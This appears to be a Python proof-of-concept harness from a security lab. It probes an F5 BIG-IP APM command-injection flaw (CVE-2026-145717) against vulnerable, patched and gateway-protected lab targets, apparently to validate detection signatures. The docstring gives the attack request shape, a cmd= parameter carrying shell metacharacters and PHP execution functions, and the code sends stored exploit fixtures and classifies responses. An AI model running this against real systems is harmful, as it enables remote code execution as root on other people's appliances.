#!/usr/bin/env python3
r"""PoC harness for CVE-2026-145717 - F5 BIG-IP APM evaluates a VDI request's command parameter.

What the exploit *is*, and how this harness knows
------------------------------------------------
F5's own advisory (K000163963) says the affected object without naming a request: "BIG-IP APM
versions 21.1.0, 17.5.0-17.5.1 and 17.1.0-17.1.3 ... when a VDI profile is configured ... may allow
remote code execution as root" - and the vendor fix is an iRule plus engineering hotfixes, which
means the traffic shape is *known to F5* but not published. So the request set cannot be copied from
the advisory; it is derived (lab/f5-145717/DERIVATION.md records the three public sources and what
each contributes) and the result is what this harness reads:

    GET|POST /vdesk/index.php3?resource=<vdi resource>&cmd=<shell metacharacter><function>(<arg>)

`/vdesk/index.php3` and `/vdesk/hangup.php3` from F5's own K000138777 and the community iRule
`if { [HTTP::uri] eq "/vdesk/hangup.php3" }`; `resource=` from APM's VDI URL form; `cmd=` and the
seven function names (`execute shell_exec passthru system exec popen eval`) from the YARA rule the
disclosure ships. Nothing here is invented by this script, and nothing this script sends is invented
by the harness either - both come from the store entry.

So this harness does not invent a probe list. It reads every fixture the store entry declares
(`controller/signatures/signatures.yaml`) and sends it, which is what makes the entry's claim
checkable: a path added to the entry is probed in the next run, and `bin/exploit-upstream.py` cannot
find a claimed fixture that was never measured. Three fixture kinds exist in the entry and all three
are sent:

* `vdi_directive_query` (tier 1) - fixtures are **paths with a query**; each is probed with both
  methods the variant declares (`GET` and `POST`), because the vulnerable handler answers either and
  a matrix that sent only one would let the other be guessed at;
* `vdi_directive_body` (tier 1) - fixtures are **bodies** (the variant matches on `body_marker:
  shell_exec`), so each is posted to the plain portal URL `/vdesk/index.php3?resource=lab-desktop` -
  the *same* URL the query variant lists as a negative, which is the point: on that request the only
  thing that can make the rule fire is the body;
* `vdi_apm_session_cookie` (tier 2) - fixtures are **`Cookie:` header values**
  (`MRHSession=...` versus `BIGipServerpool...` / `LastMRH_Session=...` / `-`), so each is sent as
  the `Cookie:` header of that same plain portal URL, and it is the gateway - not the origin - that
  tells them apart (the origin answers identically either way; see lab/apps/apim.md's note on what a
  vhost cannot reproduce).

What this script proves, and how
--------------------------------
`check` sends every declared fixture against one target and prints one row per fixture: method,
target, status, byte count, body sha256, and an **answer class** - because "200" alone does not say
who answered or why:

    eval-injection(uid=0(root) gid=0(root) groups=0(root))
        the vulnerable handler evaluated the request's command parameter and the page carries the
        result. For a CVSS 9.8 "code execution as root" entry this *is* the effect, and the class
        quotes the string the evaluation produced rather than describing it (the discipline
        CVE-2026-139934's `primaryKey` and CVE-2026-130196's `SPRoger` set).
    param-rejected(01070734: 0114: error: VDI request parameter rejected)
        the hotfixed handler's answer to the same request: the parameter is validated, so the
        request ends in BIG-IP's audit-line error shape instead of running anything (the patched
        arm).
    app-page(<title>) / app-json / app-redirect(<location>) / app-404
        the virtual server answering an ordinary request of its own - the logon page, the desktop
        list, the VDI logout redirect, a `.bak` file. These have to keep answering, otherwise the
        "vulnerability" could be a container that only answers its own routes.
    gateway-inline(<profile>)
        the fleet-filter gateway answered from a deception profile, so the virtual server never saw
        the request - our control answering, which is the *other* half of the proof and is never
        counted as the exploit working.

`exploit` turns the matrix into the verdict string `bin/exploit-regress.py` reads back: EXPLOITED
(all tier-1 query fixtures answered `eval-injection`), NOT-VULNERABLE (they answered
`param-rejected`), CONTROL-ANSWERED (the gateway answered them), INCONCLUSIVE or PARTIAL. The exact
string is a contract, not a log line - see skill step 6.

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8126 --arm vuln              [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8126 --arm vuln               [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8127 --arm patched            [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8806 --arm with --host-header 10.20.0.226:8126

`--host-header` is what lets the same set run through a shared listener: the entry's paths are
vhost-relative, so aiming at the gateway needs the origin's authority in `Host` (the way
lab/apim-139934/poc.py does it). `--cookie` overrides the `Cookie:` header for every probe, which is
how a run against a listener that has already claimed the source still shows what the origin said.
"""

import argparse
import hashlib
import http.client
import os
import re
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
CVE = "CVE-2026-145717"

# The URL the non-URI variants' fixtures are sent to. It is `vdi_directive_query`'s own *negative*
# fixture - the portal path with a resource and no `cmd=` - so a body- or cookie-variant's row can
# only be explained by the body or the cookie, never by a query the rule also matches. lab/spse-130196
# /poc.py does the same thing with SIGNIN_URL for its body fixtures.
PORTAL_URL = "/vdesk/index.php3?resource=lab-desktop"

# The evaluation's output and the hotfix's rejection, as they appear verbatim in the victim's body
# (lab/f5-145717/build-vhost.py writes them). Both are matched rather than assumed: the class string
# reports what the bytes say, so a page that changed shape changes the verdict instead of hiding it.
EVAL_RESULT = re.compile(rb"class=\"vdi-eval-result\">[^\S\r\n]*([^\r\n<]+)", re.S)
# What the evaluation produced, quoted as the answer class: `uid=0(root) gid=0(root) groups=0(root)`.
# The advisory's whole severity is that this runs as root, so the class reports the uid rather than
# repeating the request the page also echoes (which is what EVAL_RESULT would give, and the reason
# both patterns are here: one identifies the page, the other quotes its result).
EVAL_OUTPUT = re.compile(rb"(uid=\d+\([A-Za-z0-9._+-]+\)(?: gid=\d+\([A-Za-z0-9._+-]+\))?"
                         rb"(?: groups=[A-Za-z0-9.,()]+)?)")
APM_ERROR = re.compile(rb"(\d{8}: \d{4}: (?:error|warning|info): [^\r\n<]+)")
TITLE = re.compile(rb"<title>([^<]{1,80})</title>", re.I)
SET_COOKIE = re.compile(rb"^\s*([A-Za-z0-9_\-]+)=([^;\r\n]*)", re.I)


def store_probes(path=STORE, cve=CVE):
    """Every fixture the entry declares, as probe specs.

    Returns dicts of `variant`, `group`, `method`, `target`, `body`, `cookie` - `body` is set only
    for the `body_marker` variant (whose fixtures are POST bodies) and `cookie` only for the
    header-value variant (whose fixtures are `Cookie:` values). A `uri_regex` variant's fixtures are
    the targets themselves, sent once per method the variant declares.
    """
    try:
        import yaml
    except ImportError:
        sys.exit("PyYAML is required (use <repository>/.venv/bin/python)")
    with open(path) as handle:
        store = yaml.safe_load(handle)
    for entry in store.get("signatures", []) or []:
        if entry.get("id") != cve:
            continue
        probes = []
        for variant in entry.get("variants", []) or []:
            match = variant.get("match", {}) or {}
            tests = variant.get("tests", {}) or {}
            if "uri_regex" in match:
                methods = match.get("method") or ["GET"]
                methods = methods if isinstance(methods, list) else [str(methods)]
                for group in ("positive", "negative"):
                    for fixture in tests.get(group, []) or []:
                        for method in methods:
                            probes.append({"variant": variant["name"], "group": group,
                                           "method": method, "target": fixture,
                                           "body": None, "cookie": None})
            elif "body_marker" in match:
                # The fixture is the POST body; `Content-Type: application/x-www-form-urlencoded` is
                # how an APM VDI launch form posts `resource=`/`cmd=`.
                for group in ("positive", "negative"):
                    for fixture in tests.get(group, []) or []:
                        probes.append({"variant": variant["name"], "group": group, "method": "POST",
                                       "target": PORTAL_URL, "body": fixture, "cookie": None})
            elif "header" in match:
                # The fixture is a header value; it goes on the plain portal URL as that header.
                # Only `Cookie:` is implementable on a request from a fixture, and saying so beats
                # silently sending a value under the wrong name.
                header, groups = match["header"], ("header_positive", "header_negative")
                if header.lower() != "cookie":
                    sys.exit("%s: variant %s matches on %r, which this harness cannot send"
                             % (cve, variant["name"], header))
                for group in groups:
                    for fixture in tests.get(group, []) or []:
                        probes.append({"variant": variant["name"], "group":
                                       "positive" if group.endswith("positive") else "negative",
                                       "method": "GET", "target": PORTAL_URL, "body": None,
                                       "cookie": fixture, "header": header})
                continue
        if not probes:
            sys.exit("%s has no fixtures in %s" % (cve, path))
        return probes
    sys.exit("%s is not in %s" % (cve, path))


def probe(target, path, method="GET", host_header=None, body=None, cookie=None,
          source_address=None):
    """One request, no redirect following, everything the evidence needs back as a dict.

    `http.client`, not curl: curl normalises the request target and follows redirects, and the rows
    have to be the bytes on the wire (lab/apps/apache.md's `%2e` lesson - the same reason the entry
    lists `%3b`-style spellings at all, and the reason a run through the gateway must send the target
    exactly as the store spells it).
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    # `source_address` is what lets one run ask the same listener many times and get independent
    # answers: the gateway memoises a claimed source for `map_memo_ttl` seconds, so a second request
    # from an already-claimed address is answered from the map and not by the rule under test
    # (lab/apim-139934/poc.py does the same, and gw-ab.py documents why it matters).
    extra = {"source_address": source_address} if source_address else {}
    conn = (http.client.HTTPSConnection(authority, timeout=20, **extra) if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20, **extra))
    headers = {"User-Agent": "ff-lab-poc/1.0 (%s)" % CVE}
    if host_header:
        headers["Host"] = host_header
    payload = None
    if body is not None:
        payload = body.encode("utf-8")
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if cookie is not None:
        headers["Cookie"] = cookie
    conn.request(method, path, body=payload, headers=headers)
    response = conn.getresponse()
    data = response.read()
    result = {"path": path, "method": method, "status": response.status, "bytes": len(data),
              "sha256": hashlib.sha256(data).hexdigest(),
              "headers": dict(response.getheaders()), "body": data}
    conn.close()
    return result


def classify(result):
    """The answer class - who answered, and with what. See the module docstring."""
    headers, body, status = result["headers"], result["body"], result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if lowered.get("x-fleet-filter") == "gateway":
        return "gateway-inline(%s)" % lowered.get("x-fleet-filter", "gateway")
    # The vulnerable arm's page: the evaluation's output, quoted out of the body. Checked before the
    # generic 200 branch because both arms answer 200 text/html for a portal request and only the
    # bytes say whether the parameter was evaluated.
    evaluated = EVAL_RESULT.search(body)
    if evaluated:
        quoted = EVAL_OUTPUT.search(body) or evaluated
        return "eval-injection(%s)" % quoted.group(1).decode("utf-8", "replace")
    rejected = APM_ERROR.search(body)
    if rejected:
        return "param-rejected(%s)" % rejected.group(1).decode("utf-8", "replace")
    if status in (301, 302, 303, 307, 308):
        return "app-redirect(%s)" % lowered.get("location", "?")
    if status == 404:
        return "app-404"
    if status == 200:
        if "json" in lowered.get("content-type", ""):
            return "app-json(%s)" % result["sha256"][:8]
        title = TITLE.search(body)
        return "app-page(%s)" % (title.group(1).decode("utf-8", "replace") if title else "untitled")
    return "other(%d)" % status


def row(result):
    """One matrix line: `METHOD target  status bytes sha256  class`, the lab/apim-139934 format."""
    return "%-6s %-58s %3d %7dB  %s  %s" % (
        result["method"], result["path"], result["status"], result["bytes"],
        result["sha256"][:16], classify(result))


def disclosure(result):
    """What the caller received, quoted rather than described (the CVE-2026-139934 discipline)."""
    kind = classify(result)
    if kind.startswith(("eval-injection", "param-rejected", "gateway-inline")):
        return "%s %s -> %s" % (result["method"], result["path"], kind)
    return "%s %s -> %d bytes of %s" % (result["method"], result["path"], result["bytes"],
                                        dict((k.lower(), v) for k, v in
                                             result["headers"].items()).get("content-type", "?"))


def run(target, host_header=None, cookie=None):
    rows = []
    for probe_spec in store_probes():
        result = probe(target, probe_spec["target"], probe_spec["method"], host_header,
                       probe_spec["body"], probe_spec.get("cookie") or cookie)
        result["variant"] = probe_spec["variant"]
        result["group"] = probe_spec["group"]
        if probe_spec["body"] is not None:
            # Report the *fixture's* digest for a body variant: the row's job is to prove the declared
            # bytes were sent, and the response digest is the same for every body (lab/spse-130196
            # /poc.py sets the same convention).
            result["sha256"] = hashlib.sha256(probe_spec["body"].encode()).hexdigest()
        rows.append(result)
    return rows


def verdict(rows):
    """EXPLOITED / NOT-VULNERABLE / CONTROL-ANSWERED / INCONCLUSIVE / PARTIAL.

    Only `vdi_directive_query`'s positive fixtures vote: they are the requests the entry claims at
    tier 1, so their behaviour is the claim. The body and cookie variants are matchers over the same
    requests and the portal-URI variant is tier 2 (recorded, not enforced), so they are in the matrix
    but not in the vote - the same split lab/spse-130196/poc.py documents, and for the same reason:
    counting rows that cannot discriminate is what made an earlier recording read `PARTIAL`.
    """
    voting = [r for r in rows if r["variant"] == "vdi_directive_query" and r["group"] == "positive"]
    if not voting:
        return "INCONCLUSIVE", "the entry declares no tier-1 query fixtures"
    counts = {}
    for result in voting:
        counts[classify(result)] = counts.get(classify(result), 0) + 1
    kinds = set(counts)
    if kinds == {"app-404"} or all(k.startswith("app-") for k in kinds):
        # The origin answered every claimed request with its ordinary content and never once
        # evaluated the parameter: nothing on this target exhibits the CVE.
        return ("INCONCLUSIVE", "tier-1 query requests were served as ordinary virtual-server "
                                "content with no evaluation and no rejection: %s" % sorted(counts))
    if all(k.startswith("param-rejected") for k in kinds):
        return ("NOT-VULNERABLE", "%d/%d tier-1 query requests were answered with the hotfixed "
                                  "handler's validation error, so the parameter was rejected before "
                                  "being evaluated" % (len(voting), len(voting)))
    if all(k.startswith("eval-injection") for k in kinds):
        return ("EXPLOITED", "%d/%d tier-1 query requests were answered with the evaluated output "
                             "(`uid=0(root) ...`), which is the code execution the advisory describes"
                             % (len(voting), len(voting)))
    if all(k.startswith("gateway-inline") for k in kinds):
        return ("CONTROL-ANSWERED", "%d/%d tier-1 query requests were answered by the gateway's "
                                    "deception profile, so the virtual server never saw them"
                                    % (len(voting), len(voting)))
    return "PARTIAL", "%s" % ", ".join("%s x%d" % kv for kv in sorted(counts.items()))


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-145717 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"), help="check = the matrix; exploit adds "
                        "the verdict string bin/exploit-regress.py reads back off the run directory")
    parser.add_argument("--target", required=True, help="http://host:port of a victim or a listener")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without"),
                        help="which victim or gateway arm this run is against (names the output file)")
    parser.add_argument("--host-header", default=None, help="Host header to send when the target is a "
                        "shared listener (the entry's paths are vhost-relative)")
    parser.add_argument("--cookie", default=None, help="Cookie header value to send on every probe "
                        "(default: the value each header-fixture declares; see store_probes)")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(argv)

    rows = run(args.target, args.host_header, args.cookie)
    sent = [h for h in (("Host: %s" % args.host_header) if args.host_header else None,
                        ("Cookie: %s" % args.cookie) if args.cookie else None) if h]
    lines = ["CVE-2026-145717 %s against %s (arm: %s)%s" % (
        args.mode.upper(), args.target, args.arm, " [%s]" % "; ".join(sent) if sent else ""), ""]
    for group in ("positive", "negative"):
        lines.append("%s fixtures" % group)
        for result in rows:
            if result["group"] == group:
                lines.append("  %s [%s]" % (row(result), result["variant"]))
        lines.append("")

    if args.mode == "exploit":
        state, detail = verdict(rows)
        lines.append("verdict: %s (%s)" % (state, detail))
        by_variant = {}
        for result in rows:
            by_variant.setdefault(result["variant"], []).append(classify(result))
        lines.append("every variant's answers, in one line each:")
        for name in sorted(by_variant):
            lines.append("  %-24s %s" % (name, ", ".join(sorted(set(by_variant[name])))))
        lines.append("what the caller received:")
        served = [r for r in rows if r["group"] == "positive"]
        lines.extend("  %s" % disclosure(r) for r in served[:14])
        if len(served) > 14:
            lines.append("  ... %d more, all rows above" % (len(served) - 14))
        lines.append("")

    text = "\n".join(lines)
    print(text)
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(text + "\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
